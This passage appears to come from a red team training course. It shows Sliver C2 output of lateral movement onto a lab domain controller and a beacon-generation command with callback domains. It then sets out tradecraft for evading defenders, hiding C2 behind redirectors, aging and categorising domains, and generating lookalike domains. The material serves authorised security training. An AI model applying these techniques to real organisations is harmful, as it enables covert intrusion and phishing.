[*] Uploaded service binary to \\dc01.ad.greycliffbank.com\C$\l5JYCf6.exe
[*] Waiting a bit for the file to be analyzed ...
[*] Successfully started service on dc01.ad.greycliffbank.com (C:\\l5JYCf6.exe)
[*] Successfully removed service JumpService on dc01.ad.greycliffbank.com
```

Running `pivots` again confirms that an implant is now connected to our named pipe. From there, you can run `use` to interact with the new session on `DC01`. Notice that the remote address is displayed as `172.16.10.20:58426->LOVELY_WALL->`, showing the traffic chaining back through our `WRK01` implant:

```shell
[10.129.245.240] sliver (LOVELY_WALL) > pivots

 ID   Protocol     Bind Address       Number Of Pivots 
==== ============ ================== ==================
  1   Named Pipe   \\.\pipe\academy                  1 

[10.129.245.240] sliver (LOVELY_WALL) > use

┃ Select a session or beacon:
┃ > SESSION  93a874ca  LUCKY_ABOLISHMENT  172.16.10.20:58426->LOVELY_WALL->  DC01   GREYCLIFFBANK\DC01$    windows/amd64
┃   SESSION  c1f8464e  LOVELY_WALL        172.16.10.20:58426                 WRK01  GREYCLIFFBANK\e.jones  windows/amd64
┃   BEACON   485f486e  LOVELY_WALL        172.16.10.20:58319                 WRK01  GREYCLIFFBANK\e.jones  windows/amd64

↑ up • ↓ down • / filter • enter submit

[10.129.245.240] sliver (LUCKY_ABOLISHMENT) > info

        Session ID: 93a874ca-4d6b-4a84-901d-af097515040f
              Name: LUCKY_ABOLISHMENT
          Hostname: DC01
              UUID: dc213942-6860-2c64-9271-9f42d96dd3da
          Username: GREYCLIFFBANK\DC01$
               UID: S-1-5-18
               GID: S-1-5-18
               PID: 1284
                OS: windows
           Version: Server 2016 build 17763 x86_64
            Locale: en-US
              Arch: amd64
         Active C2: 
    Remote Address: 172.16.10.20:58426->LOVELY_WALL->
         Proxy URL: 
Reconnect Interval: 1m0s
     First Contact: Mon Nov 30 13:36:16 PST 2026 (4m40s ago)
      Last Checkin: Mon Nov 30 13:40:16 PST 2026 (40s ago)
```

As `DC01$`, we might continue by establishing domain-wide persistence, for example by forging a [Golden Certificate](https://bloodhound.specterops.io/resources/edges/golden-cert) ([DPERSIST1](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)). That, however, is not within the focus of this crash course.

#### Logs

Throughout this operation, Sliver recorded all activity on both the `client-side` and `server-side` across various log files. As covered in previous modules, comprehensive logs are crucial to any red team exercise, providing the raw material required for deconfliction and reporting.

Client-side logs are located at `~/.sliver-client/logs/console`:

```shell
ls -l ~/.sliver-client/logs/console
total 10076
-rw------- 1 william william       0 Oct 23 15:34 2026-10-23_15-34-49.log
-rw------- 1 william william      93 Oct 23 15:37 2026-10-23_15-37-02.log
-rw------- 1 william william      93 Oct 23 15:37 2026-10-23_15-37-07.log
-rw------- 1 william william      93 Oct 23 15:37 2026-10-23_15-37-51.log
-rw------- 1 william william     193 Oct 23 15:41 2026-10-23_15-37-56.log
...SNIP...
-rw------- 1 william william    1178 Oct 23 15:34 asciicast_2026-10-23_15-34-49.log
-rw------- 1 william william    1128 Oct 23 15:37 asciicast_2026-10-23_15-37-02.log
-rw------- 1 william william    1570 Oct 23 15:37 asciicast_2026-10-23_15-37-07.log
-rw------- 1 william william    1631 Oct 23 15:37 asciicast_2026-10-23_15-37-51.log
-rw------- 1 william william    3061 Oct 23 15:41 asciicast_2026-10-23_15-37-56.log
...SNIP...
```

Server-side log files are located at `~/.sliver/logs`.

```shell
ls -lah /root/.sliver/logs
total 16M
drwx------  3 root root 4.0K Nov  4 22:30 .
drwx------ 10 root root 4.0K Nov  6 20:29 ..
-rw-------  1 root root  15M Nov  6 20:44 audit.json
drwx------  4 root root 4.0K Nov  6 20:27 clients
-rw-------  1 root root 2.0K Nov  6 20:40 console.log
-rw-------  1 root root 646K Nov  6 20:55 sliver.json
-rw-------  1 root root 337K Nov  6 20:55 sliver.log

ls -lah /root/.sliver/logs/clients
total 28K
drwx------ 3 root root 4.0K Nov 11 01:01 .
drwx------ 3 root root 4.0K Nov  6 20:59 ..
-rw------- 1 root root 1011 Nov  6 20:59 asciicast_2026-11-06_20-59-00.log
-rw------- 1 root root 2.0K Nov 11 01:00 asciicast_2026-11-11_01-00-17.log
drwx------ 2 root root 4.0K Nov 11 01:08 htb-student
-rw------- 1 root root   88 Nov  6 20:59 json_2026-11-06_20-59-02.log
-rw------- 1 root root  224 Nov 11 01:01 json_2026-11-11_01-00-56.log
```


# Infrastructure Design Principles
---

In the previous section, we executed an implant on `WRK01` that called back to our C2 server directly via plain HTTP. While that worked for a basic walkthrough, consider how suspicious that activity would look to defenders during a real engagement.

#### Network Traffic

Ignoring implant behavior on the host itself for now (since AV was disabled), let us observe the network traffic in [Wireshark](https://www.wireshark.org/). There are a few things that stick out:

- `WRK01` sends HTTP requests multiple times per minute (due to our `10-second` sleep interval and default jitter) directly to a raw IP address rather than a domain name.
- The traffic traverses the network over unencrypted HTTP instead of HTTPS.
- The requests are for [JavaScript/PHP](https://sliver.sh/docs/?name=HTTPS%20C2#implant-side) files, yet the request and response bodies contain [encoded data](https://sliver.sh/docs/?name=HTTPS%20C2#implant-side) that bears no resemblance to valid JavaScript or PHP.

<!-- TODO: Image - Update with 172.16.0.10 address -->
![](images/module-544-011.png)

<div class="card bg-light mb-6">
    <div class="card-body">
        <p class="mb-0"><strong>Note:</strong> Sliver uses various <a href="https://sliver.sh/docs/?name=HTTPS%20C2#implant-side">encoding schemes</a> to obfuscate HTTP/S traffic, including base64, gzip, and PNG. The request in the screenshot above uses the "English" encoder.</p>
    </div>
</div>

#### Port Scan

Going one step further and running a simple [Nmap](https://nmap.org/) scan against the C2 server's IP address reveals:

- A Golang [net/http](https://pkg.go.dev/net/http) server which does not actually seem to serve any content.
- Sliver's default multiplayer port (`31337/tcp`), and its [default TLS certificate](https://www.shodan.io/search?query=product%3Asliver) which has the subject `CN=multiplayer` and issuer `CN=operators`.

```shell
nmap -p- -sV -sC 172.16.0.10
...SNIP...
PORT      STATE  SERVICE    VERSION
22/tcp    open   ssh        OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
...SNIP...
80/tcp    open   http       Golang net/http server
| http-methods: 
|_  Supported Methods: GET POST
|_http-title: Site does not have a title.
...SNIP...
31337/tcp open   ssl/Elite?
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=multiplayer
| Subject Alternative Name: DNS:multiplayer
| Issuer: commonName=operators
| Public Key type: ec
| Public Key bits: 256
| Signature Algorithm: ecdsa-with-SHA384
| Not valid before: 2026-05-13T22:30:12
| Not valid after:  2028-05-12T22:30:12
| MD5:     989e 91b1 bbf7 ad73 34c0 8787 aa71 73f2
| SHA-1:   9bd6 24f1 bf87 8410 a8b6 bf2e 1334 8a8d 6329 8eea
|_SHA-256: 21c1 8b44 2129 bdc3 a812 f85a e6b7 8369 e3a7 a876 9b54 893b 9bbd e562 ed9c 9e05
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port80-TCP:V=7.98%I=7%D=11/14%Time=6AF90E64%P=x86_64-pc-linux-gnu%r(Get
...SNIP...
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

All of this would be more than enough reason to add `172.16.0.10` to a firewall blocklist, which would have ended the operation for us right away. In this section, we will discuss the concepts behind designing `resilient red team infrastructure` that does not fall apart the first time the blue team responds.

## Not Just Mindset

In a [previous module](https://academy.hackthebox.com/app/module/542), we discussed how red team operators differ from penetration testers in `mindset`. The `infrastructure` required to support an engagement is another major divide between the two disciplines.

#### Penetration Test Infrastructure

(Network) penetration testing typically requires minimal infrastructure. As there is no need to be stealthy, testers can show up to a client's office with a laptop and connect directly into their network via an Ethernet port. Other times, e.g., in the case of remotely performed internal penetration tests, the testers might send the client a [drop box](https://www.sprocketsecurity.com/blog/penetration-testing-dropbox-setup-part1) and instruct them to plug it into their network, which the testers can then connect to and either run their tools from directly, or tunnel their traffic through.

![](images/module-544-017.png)

#### Basic Red Team Infrastructure

Basic red team infrastructure might consist of a single internet-facing team server, paired with a domain that handles everything. For example, C2 traffic via `https://api.rti-1.com`, payload delivery via `https://cdn.rti-1.com`, and phishing mail sent from `account-protection@rti-1.com` through an email delivery service (e.g., [Mailgun](https://www.mailgun.com/) or [SendGrid](https://www.twilio.com/en-us/sendgrid)).

![](images/module-544-016.png)

Although simple, this setup works and it is quick and cheap to stand up. The problem is that every component `shares fate` with every other component. Consider the following events which are not unlikely to occur during an engagement:

- A user reports a suspicious email sent from `account-protection@rti-1.com`. In turn, the blue team adds `rti-1.com` to their email gateway/web proxy blocklists. Because `api` and `cdn` are both subdomains of the `rti-1.com` domain, any existing and/or future C2/payload delivery traffic is instantly cut off.
- An email security gateway/AV/EDR solution runs the payload in a sandbox, and observes the IP address it called back to. This `IP address` is then blocked at the perimeter, resulting in the team server being cut off.

In either case, a single detection burns the entire operation. For the red team to recover, it means `rebuilding everything` from scratch and `re-establishing access` to the target network.

`Modern red team infrastructure` is designed around the assumption that individual components `will eventually get burned`, and that this should be both `survivable and cheap`. Before we practice building any infrastructure, let us take a look at what it needs to withstand, and the design principles that follow.

## Threat Model

As with any security design, we begin with a `threat model` by asking what threats are posed to our infrastructure, who poses them, and how we can mitigate the risks. In our case, we should consider the following four threats (at a minimum):

| Actor | Examples | Posed Threats |
|---|---|---|
| `Blue Team` | SOC analysts, threat hunters, incident responders | The blue team might block IP addresses and domains, extract C2 configurations from implants, report our accounts to registrars/hosting providers, etc. |
| `Automated Security Controls` | AV/EDR, email gateways, web proxies | Automated controls might analyze our payloads, categorize domains, inspect network traffic, analyze behavior, etc. |
| `Internet-wide Scanners` | [Shodan](https://www.shodan.io), [Censys](https://censys.com), [Hunt.io](https://hunt.io) | Scanners continuously fingerprint and index services, specifically looking for malicious infrastructure, etc. |
| `Other Attackers` | - | Real attackers might exploit vulnerabilities in our C2 software or brute-force exposed management services, etc. |

## Design Principles

There are two important concepts we should think about when designing resilient red team infrastructure:

- An asset is `burned` once it has been identified as malicious. Burned assets might be blocked, monitored, and/or actively investigated, so red teams `should not continue using them`.
- The `blast radius` of a detection is everything that gets `burned` alongside. The goal of modern infrastructure design is largely about `minimizing the blast radius` of any single detection.

The following `seven principles` are what turn the basic setup into a modern one. Again, most of them are based on `limiting blast radius`, and they tend to reinforce each other:

- `Functional segregation`: Each operational function should have its own server/domain.
- `Redirectors`: Backend servers should be masked by routing all target-facing traffic through disposable/easily replaceable redirectors.
- `Backend security`: Backend servers should be hidden inside private networks, and operator access should be restricted to secure, indirect VPN connections.
- `Redundancy`: Continuity should be ensured by compiling multiple callback endpoints into implants to survive asset burns.
- `C2 tiering`: Interactions should be tiered by purpose, to protect long-term remote access.
- `Channel selection`: Communication protocols should be matched to target network traffic/egress firewall rules, as well as emulated threat actors.
- `Monitoring`: Redirector logs should be aggregated/analyzed to proactively detect blue team activity before assets are burned.

#### Functional Segregation

Instead of a single server handling C2, payload delivery, and phishing, it is recommended that each `function` have its own server/domain. Phishing/payload domains, for example, are exposed to automated controls and tend to get burned quickly, whereas well-configured C2 channels may survive the entire engagement. Keeping everything separate means, e.g., a burned phishing domain does not impact anything other than our phishing operations.

![](images/module-544-015.png)

The same concept applies to `indicators`. If two assets share an indicator, defenders can [pivot](https://medium.com/@anyrun/threat-intelligence-pivoting-actionable-insights-behind-indicators-f68e1d1b60a7) from one to the other, or reports/bans might affect multiple assets (in the case of registrars/cloud providers). Indicators that should be thought about include:

- IP addresses
- Domains
- SSL/TLS certificates
- JA4+ fingerprints
- WHOIS information
- Naming patterns
- Registrar and cloud provider accounts

Of course, we cannot avoid every overlap, and we should not break Terms of Service by supplying fake information to service providers. That said, we should make deliberate, risk-informed decisions about which assets are permitted to share underlying infrastructure.

#### Redirectors

Targets should never communicate directly with C2, payload, or phishing servers. Instead, traffic should be routed through `redirectors`, a.k.a., disposable servers whose only job is to forward `legitimate` traffic to the backend. This is so that if/when the blue team blocks a redirector's IP address/domain, we would only need to replace the redirector to continue operations.

![](images/module-544-014.png)

There are several types of redirectors, which we will come back to in later sections:

| Redirector Type | Description | Examples |
|---|---|---|
| Dumb pipe | Blindly forwards all incoming traffic to a backend server | [socat](https://linux.die.net/man/1/socat), [iptables](https://linux.die.net/man/8/iptables), etc. |
| Smart/filtering | Inspects/redirects incoming packets based on defined rules | [Apache2](https://httpd.apache.org/) (with [mod_rewrite](https://httpd.apache.org/docs/current/mod/mod_rewrite.html)), [nginx](https://nginx.org/), [Caddy](https://caddyserver.com/), etc. |
| Managed (CDN/Serverless) | Similar to smart/filtering, but has the added bonus of trusted domain/IP addresses | [Azure Front Door](https://learn.microsoft.com/en-us/azure/frontdoor/front-door-overview), [Azure Functions](https://azure.microsoft.com/en-us/products/functions), [Amazon CloudFront](https://aws.amazon.com/cloudfront/), [Amazon API Gateway](https://aws.amazon.com/api-gateway/), [Cloudflare Workers](https://www.cloudflare.com/products/workers/), etc. |

The benefit of `smart` redirectors is that they can be configured to serve different content to different visitors. For example, requests matching expected C2 traffic can be proxied to the C2 server, while everything else (e.g., scanners, sandboxes, blue teamers) is served decoy content or redirected to a legitimate website.

`Managed` redirectors are a great option too, as they allow implants to communicate with high-reputation domains/IP ranges (e.g., `*.azurefd.net`, `*.cloudfront.net`, `*.workers.dev`) that defenders cannot easily block without impeding legitimate business traffic.

![](images/module-544-013.png)

<div class="card bg-light mb-6">
    <div class="card-body">
        <p class="mb-0"><strong>Note:</strong> For redirectors to be effective, the backend servers they are fronting must <code>only accept traffic from the redirector</code>. Otherwise, defenders who determine the "real" IP address could bypass it.</p>
    </div>
</div>

When configuring redirectors, the goal is to make them appear completely unremarkable to both automated scanners and human analysts: 

- `Domains`: Freshly registered/uncategorized domains should be avoided, as many web filters will block them by default. We will get back to this in the next section.
- `SSL/TLS certificates`: Valid, publicly trusted certificates should be used, as opposed to self-signed or default C2 options.
- `Decoy content`: Anyone who visits the redirector directly should be served plausible decoy content. AI/LLMs make this very easy nowadays.

#### Backend Security

With redirectors fronting every server, there is no need for our backend to be exposed to the internet. It is recommended to place backend servers within private networks (e.g., [DigitalOcean VPC](https://www.digitalocean.com/products/vpc)) and configure firewall rules so they only accept traffic from their designated redirectors. Operators can then connect securely to the backend through a dedicated management gateway, such as a  [WireGuard](https://www.wireguard.com/)VPN server.

Of course, backend servers will still need to be able to reach out to the internet (e.g., to download and install updates). The way this is done depends on your previous infrastructure choices, but in [DigitalOcean](https://www.digitalocean.com/), for example, this can be done by setting up a [NAT gateway](https://docs.digitalocean.com/products/networking/vpc/how-to/create-nat-gateway/), alongside a strict egress [firewall](https://docs.digitalocean.com/products/networking/firewalls/).

![](images/module-544-012.png)

Over the course of an engagement, the team server accumulates plenty of sensitive client data (e.g., credentials, password hashes, screenshots, files, etc.). Besides simply hiding infrastructure from scanners and analysts, red teams have a `responsibility to keep client data secure`. The tooling used by red teams is not exempt from vulnerabilities:

| CVE ID | Framework | Description |
|---|---|---|
| [CVE-2022-42948](https://nvd.nist.gov/vuln/detail/cve-2022-42948) | [Cobalt Strike](https://www.cobaltstrike.com/) < 4.7.2 | Crafted HTML payloads sent via a Beacon trigger RCE on operator machines  |
| [CVE-2026-34227](https://www.cve.org/CVERecord?id=CVE-2026-34227) | [Sliver](https://github.com/bishopfox/sliver) < 1.7.4 | Clicking a malicious link lets unauthenticated attackers hijack all active Sliver C2 sessions |
| [CVE-2024-6127](https://nvd.nist.gov/vuln/detail/cve-2024-6127) | [Empire](https://github.com/BC-SECURITY/Empire) < 5.9.3 | Unauthenticated path traversal lets remote attackers upload arbitrary files and achieve RCE on teamservers |

#### Redundancy

`Redundancy` allows the engagement to continue even if/when a few domains or redirectors are burned. For example, using `multiple callback endpoints per implant`. Most mature C2 frameworks allow compiling multiple endpoints into a single implant, as well as a strategy for choosing between them. For example, Sliver's `generate` command accepts [multiple connection strings](https://sliver.sh/docs/?name=HTTPS%20C2#multiple-domains) along with a `--strategy` flag (`s` for sequential, `r` for random):

```shell
[10.129.245.240] sliver > generate beacon --https api.rti-1.com,sync.rti-6.com --strategy s ...
```

![](images/module-544-020.png)

#### C2 Tiering

The idea of `C2 tiering` is to have multiple C2 servers for different purposes. Interactive work is noisy and will eventually be noticed, whereas implants that check in once a day might never be caught. For this reason, mature red teams split their C2 into `tiers` such as:

- `Long-term`: Intended as a backup to regain access, with check-in intervals of hours to days.
- `Short-term`: Light tasking and spawning interactive implants. Callback intervals of minutes to hours.
- `Interactive`: Meant for hands-on/real-time work (e.g., Sliver `session`)

The rule is that tiers should only spawn `downwards`. That is, `long-term` implants should spawn `short-term` implants, and `short-term` implants should spawn `interactive` ones, but never the other way around.

![](images/module-544-019.png)

#### Channel Selection

Every communication `channel` requires distinct infrastructure, and the channels we choose should depend on outbound network egress rules, the operational purpose of the channel, and the threat actor being emulated. The most common channels are `HTTPS`, `DNS`, and `third-party services`.

`HTTPS` is by far the most common choice, as practically every network allows outgoing web traffic. Most C2 frameworks allow you to shape implant requests using malleable `profiles` so they blend in with legitimate traffic (as opposed to the default encoded Sliver traffic we observed at earlier.)

`Third-party services` are a unique case where both the implant and team server communicate through a trusted external platform (e.g., [Microsoft Graph](https://learn.microsoft.com/en-us/graph/overview), [Slack](https://slack.com/)), , reducing the amount of custom infrastructure we need to deploy and maintain. Because the traffic flows to reputable domains, this approach often blends seamlessly into normal enterprise activity.

#### Monitoring

Ideally, we want to know when defenders start investigating our infrastructure `before` any assets are blocked. If everything was set up correctly, all target traffic should pass through our redirectors, and so their access logs are a great source of information. Logs should ideally be aggregated in a central location (e.g., with [rsyslog](https://www.rsyslog.com/)), so that operators have a single place to look. Things we might want to look out for include:

- Requests originating from security vendors, automated sandboxes, or cloud providers (identified by ASN, IP range, or `User-Agent` string).
- Requests hitting unique URLs that were only embedded inside specific payloads or phishing emails.
- Direct HTTP requests to redirector IP addresses or probes for non-existent paths, which typically indicate automated internet scanners.

Besides redirector traffic, we also might want to watch out for:

- Implant hashes appearing on [VirusTotal](https://www.virustotal.com/gui/) (of course, never upload your own payload)
- Domains being recategorized or added to threat intelligence blocklists (we will expand on this in the next section)

With these principles in mind, we should end up with something resembling `modern red team infrastructure`. Targets communicate with backend servers exclusively through redirectors or trusted third-party services, every operational function is isolated onto its own server and domain, backend servers remain shielded from the public internet, and C2 is tiered.

![](images/module-544-018.png)


# Domain Names
---

`Domain names` are one of the most important assets in red team infrastructure. Defenders know this, of course, and part of network defense is `judging domains` based on various characteristics. In this section, we will discuss how defenders evaluate domains and what we should consider when acquiring and preparing domains ahead of red team engagements.

## How Are Domains Judged?

When a user/implant reaches out to a domain from inside a corporate network, that request often passes through one or more security controls, such as a [next-generation firewall (NGFW)](https://www.cloudflare.com/learning/security/what-is-next-generation-firewall-ngfw/), and/or a [secure web gateway (SWG)](https://www.cloudflare.com/learning/access-management/what-is-a-secure-web-gateway/). These controls consider various properties of the domain, including: `age`, `categorization`, `reputation`, and `appearance`, to determine whether the traffic should be allowed or inspected.

![](images/module-544-021.png)

#### Domain Age

Attackers burn through domains quickly, so new domains are `inherently suspicious`. [Palo Alto Networks](https://www.paloaltonetworks.com/), for example, marks domains as `newly-registered` if they were [registered or changed ownership within the last 32 days](https://docs.paloaltonetworks.com/pan-os/10-0/pan-os-admin/url-filtering/url-categories/url-risk-categories), and recommends `blocking this category by default`. Other vendors have similar categories, e.g., [Zscaler](https://www.zscaler.com/) has [Newly Registered and Observed Domains](https://help.zscaler.com/zia/about-url-categories).

```shell
whois hackthebox.com | grep Date

   Updated Date: 2026-05-15T15:03:57Z
   Creation Date: 2010-03-18T03:26:29Z
   Registry Expiry Date: 2027-03-18T03:26:29Z
Updated Date: 2026-05-15T15:03:57Z
Creation Date: 2010-03-18T03:26:29Z
Registrar Registration Expiration Date: 2027-03-18T03:26:29Z
```

Domain age is more than just the creation date, however. A domain that was registered `three years ago` but left unused until `yesterday` will still look suspicious and be marked as such by many vendors.

#### Domain Categorization

Web security controls assign domains one or more [categories](https://docs.paloaltonetworks.com/advanced-url-filtering/administration/url-filtering-basics/url-categories) (e.g., `Government`, `Financial Services`, `Phishing`) based on the content they point to, and organizations write policies based on those categories. Common policies and recommendations include blocking `Uncategorized/Unknown` domains, blocking risky categories (e.g., `Dynamic DNS`, `Newly Registered`), or allowing only a set of approved categories.

![](images/module-544-024.png)

Vendors maintain their own category databases, so one domain can be (and often is) `categorized differently by different vendors`. Knowing the `specific security controls` in place at a target organization is therefore quite beneficial. The following table lists some common vendors and the pages they provide to allow users to look up domain categories, as well as request recategorization:

| Vendor | Category Lookup Page | Example: `hackthebox.com` |
|---|---|---|
| [Palo Alto Networks](https://www.paloaltonetworks.com/) | [Test A Site](https://urlfiltering.paloaltonetworks.com) | Computer-and-Internet-Info |
| [Fortinet](https://www.fortinet.com/) | [FortiGuard Web Filter Lookup](https://www.fortiguard.com/webfilter) | Information and Computer Security |
| [Symantec (Broadcom)](https://www.broadcom.com/products/cybersecurity) | [Symantec Blue Coat](https://sitereview.bluecoat.com) | Computer/Information Security |
| [Cisco Talos Intelligence](https://www.talosintelligence.com/) | [Intelligence Search](https://talosintelligence.com/reputation_center) | Computer Security |
| [McAfee](https://www.mcafee.com/) | [Site Lookup](https://sitelookup.mcafee.com) | Information Security |
| [Trend Micro](https://www.trendmicro.com/en_us/business.html) | [Site Safety Center](https://global.sitesafety.trendmicro.com) | Untested |
| [OpenText](https://www.opentext.com/) | [URL/IP Lookup](https://support.threatintel.opentext.com/tools/url-ip-lookup.php) | Training and Tools |
| [Check Point](https://www.checkpoint.com/) | [URL Categorization](https://usercenter.checkpoint.com/ucapps/urlcat) (requires account) | - |
| [Zscaler](https://www.zscaler.com/) | [Site Review](https://sitereview.zscaler.com) (requires account) | - |

#### Domain Reputation

Besides categories, domains (and IP addresses) have `reputations` calculated based on various factors that vary from vendor to vendor. Threat intelligence feeds and services such as [Spamhaus](https://www.spamhaus.org/domain-reputation/), [Google Safe Browsing](https://transparencyreport.google.com/safe-browsing/search), and [VirusTotal](https://www.virustotal.com) all track domains that have been involved in `malware delivery`, `phishing`, and/or `C2`, and a domain that has been flagged once may stay flagged for a long time.

![](images/module-544-023.png)

#### Domain Appearance/Lexical Analysis

Domain names themselves are typically analyzed. Security controls, as well as defenders, look for suspicious domains including lookalikes of well-known companies (e.g., `microsoft-account.xyz`), random-looking strings typical of [domain generation algorithms (DGAs)](https://attack.mitre.org/techniques/T1568/002/), unusually long subdomains (indicative of [DNS tunneling](https://www.paloaltonetworks.com/cyberpedia/what-is-dns-tunneling)), and top-level domains (TLDs) that are commonly abused (e.g. [.xyz](https://gen.xyz/), [.top](https://www.nic.top/en/)).

#### TLS Inspection Exceptions

Many organizations `decrypt/inspect outbound HTTPS traffic` at their proxy/firewall. This can be an issue for C2 traffic, since decryption exposes `request paths, headers, and bodies`. Decrypting all traffic, however, can cause technical issues for the organization, as well as privacy and/or regulatory problems, so [decryption exclusions](https://docs.paloaltonetworks.com/network-security/decryption/administration/decryption-exclusions) are not uncommon. Certain domain categories such as `financial services`, `health/medicine`, and `government services` are more likely to be excluded due to their sensitive nature. For red teams, this means that getting a domain used for C2 traffic categorized in a specific way can be very useful in certain environments, as traffic may pass through without being decrypted at all.

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> Never assume that a category is excluded from decryption just because it commonly is. Every company configures this differently, and decrypting everything is common vendor advice.
    </p>
  </div>
</div>

## Acquiring Domains (for Red Team Engagements)

Domains should fit their purpose, e.g., a domain used for `C2 traffic` should look like something that would realistically generate regular, automated HTTPS traffic, such as a `software update service`, an `analytics/telemetry endpoint`, or a [content delivery network (CDN)](https://www.cloudflare.com/learning/cdn/what-is-a-cdn/). A payload hosting domain, for example, might try to masquerade as a `file sharing` or `document service`. There are two common ways domains are acquired for red team engagements: `registering and aging new domains`, and buying `expired domains`.

#### Registering and Aging New Domains

Of course, the obvious approach is to simply `register a brand new domain`. The problem with this, however, is that you end up with `newly registered` and `uncategorized` domains that are likely to be blocked or, at a minimum, heavily scrutinized. Many red teams, therefore, maintain collections of domains, registered months in advance of any engagement, putting up realistic content, and getting them categorized, so that a set of `"aged domains"` is always ready when an engagement starts, or a replacement is needed.

#### Expired Domains

Domain names do not remain registered forever. They must be `renewed` in order to stay active, otherwise they expire and `can be registered again`. The idea of acquiring expired domains is that these may come with years of `history`, existing `categorization`, and even `inbound links` from other websites. There are websites, such as [ExpiredDomains.net](https://www.expireddomains.net), that list domains that have recently expired, or are about to, and although intended for those in the business of [domain investing](https://en.wikipedia.org/wiki/Domain_name_speculation), it can be a very valuable tool for red teams.

![](images/module-544-022.png)

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> Before buying an expired domain, it is worth checking to see if the domain previously hosted malware or anything that might have gotten it flagged (e.g., with <a href="https://web.archive.org">Wayback Machine</a>).
    </p>
  </div>
</div>

#### Lookalike Domains

We touched on the subject of `lookalike domains` from a defenders point of view. For red teams, there are many tactics that are used to come up with such domains, including:

| Tactic | Description | Example: `hackthebox.com` |
|---|---|---|
| Omission | Drop a character from the original domain | `hackthebx.com` |
| Hyphenation | Insert hyphens between words of the original domain | `hack-the-box.com` |
| Repetition | Duplicate a character that appears in the original domain | `hacktthebox.com` |
| Transposition | Swap the order of two adjacent characters | `hacktehbox.com` |
| Typosquatting | Replace a character (with a keyboard-adjacent one) to mimic a typo | `hsckthebox.com` |
| Homoglyph | Replace a character with a visually similar one (e.g., a digit or an [IDN](https://en.wikipedia.org/wiki/Internationalized_domain_name) lookalike) | `hàckthebox.com` |
| Addition | Append or insert an extra character the original does not have | `hacktheboxs.com` |
| TLD-squatting | Keep the name, but change the top-level domain (TLD) | `hackthebox.top` |
| Combosquatting | Append a plausible keyword to the real brand name | `hackthebox-login.com` |
| Subdomain spoofing | Place the real domain as a subdomain of an attacker-owned one | `hackthebox.com.login-portal.net` |

There are tools such as [dnstwist](https://github.com/elceef/dnstwist) and [urlcrazy](https://github.com/urbanadventurer/urlcrazy) that can be used to automatically generate and check the registration information of lookalike domains. In the example below, `dnstwist` is installed in a virtual environment:

```shell
python3 -m venv venv

source venv/bin/activate

(venv) pip3 install dnstwist[full]
Collecting dnstwist[full]
 Using cached dnstwist-20250130-py3-none-any.whl.metadata (852 bytes)
Collecting dnspython>=1.16.0 (from dnstwist[full])
 Using cached dnspython-2.9.2-py3-none-any.whl.metadata (5.8 kB)
Collecting geoip2>=4.0.0 (from dnstwist[full])
 Using cached geoip2-5.3.0-py3-none-any.whl.metadata (19 kB)
...SNIP...
```

Then, a dictionary file is downloaded and used with the tool to generate registered lookalike variations for `microsoft.com`:

```shell
(venv) curl -s https://raw.githubusercontent.com/elceef/dnstwist/refs/heads/master/dictionaries/english.dict -o english.dict

(venv) dnstwist --dictionary ./english.dict --fuzzers 'omission,vowel-swap,transposition,dictionary' --registered microsoft.com
     _           _            _     _
  __| |_ __  ___| |___      _(_)___| |_
 / _` | '_ \/ __| __\ \ /\ / / / __| __|
| (_| | | | \__ \ |_ \ V  V /| \__ \ |_
 \__,_|_| |_|___/\__| \_/\_/ |_|___/\__| {20250130}

started 20 scanner threads
permutations: 100.00% of 238 | found: 130 | eta: 0m 00s | speed: 120 qps

...SNIP...
dictionary     www-microsoft.com           103.224.182.243 NS:ns1.abovedomains.com MX:park-mx.above.com
dictionary     microsoftadmin.com          103.224.182.245 NS:ns1.abovedomains.com MX:park-mx.above.com
dictionary     microsoft-online.com        103.224.182.246 NS:ns1.abovedomains.com MX:park-mx.above.com
...SNIP...
omission       icrosoft.com                20.112.250.133 NS:ns1-09.azure-dns.com
omission       microoft.com                20.112.250.133 NS:ns1-08.azure-dns.com
omission       microsft.com                20.112.250.133 NS:ns1-09.azure-dns.com
...SNIP...
transposition  mcirosoft.com               !ServFail !ServFail NS:!ServFail
transposition  microosft.com               103.224.182.251 NS:ns1.abovedomains.com MX:park-mx.above.com
transposition  imcrosoft.com               13.248.169.48 NS:ns1.afternic.com MX:
...SNIP...
vowel-swap     micresoft.com               103.224.182.239 NS:ns1.abovedomains.com MX:park-mx.above.com
vowel-swap     micrusoft.com               13.223.25.84 2600:1f18:4ae:c605:dd5d:b838:5816:d7fb NS:nsg1.namebrightdns.com
vowel-swap     macrosoft.com               13.248.169.48 NS:ns1.afternic.com MX:
...SNIP...
```

#### Categorizing Domains

Once a domain has been acquired, it needs content and a category (or in the case of expired domains, to maintain its category). The process of categorizing a domain is straightforward:

1. Develop and host a `believable` website that `matches the category` you want, avoiding placeholder text and obviously cloned sites.
2. `Wait` for the vendors' crawlers to find the site naturally, or `submit` the domain to each vendor for categorization using their respective lookup sites (listed above).
3. `Check the result` with each vendor, and resubmit if necessary.
4. `Maintain the site/content` throughout the entire life of the domain. Domains are periodically re-evaluated, and so a site that changes/disappears may be recategorized.

The last point is very relevant for redirectors, as we want to make sure that our domains `maintain a legitimate look/feel` to crawlers, scanners, and analysts. Luckily for us, developing believable websites and content has never been quicker or easier thanks to AI/LLMs.

![](images/module-544-025.png)


# HTTP/S Redirectors
---

`HTTPS` is by far the most commonly used channel for `egress` C2 communication, because normal network traffic includes so much of it, and therefore it is easier to blend in. In this section, we will build our first bit of infrastructure. Specifically, we will set up an `HTTPS redirector` in front of a `Sliver HTTPS listener` that proxies legitimate C2 traffic to the server, and redirects all other requests to a decoy website.

![](images/module-544-026.png)

#### Lab Reference

The lab in this section uses six different machines. To make things simpler, the `names`, `IP addresses`, and `credentials` for each machine are listed in the table below.

| Name | IP | Internal IP | Access | User | Password |
| -- | -- | -- | -- | -- | -- |
| `rti-sliver` | DHCP | `172.16.0.10` | SSH | `htb-student` | `redteaminfra` |
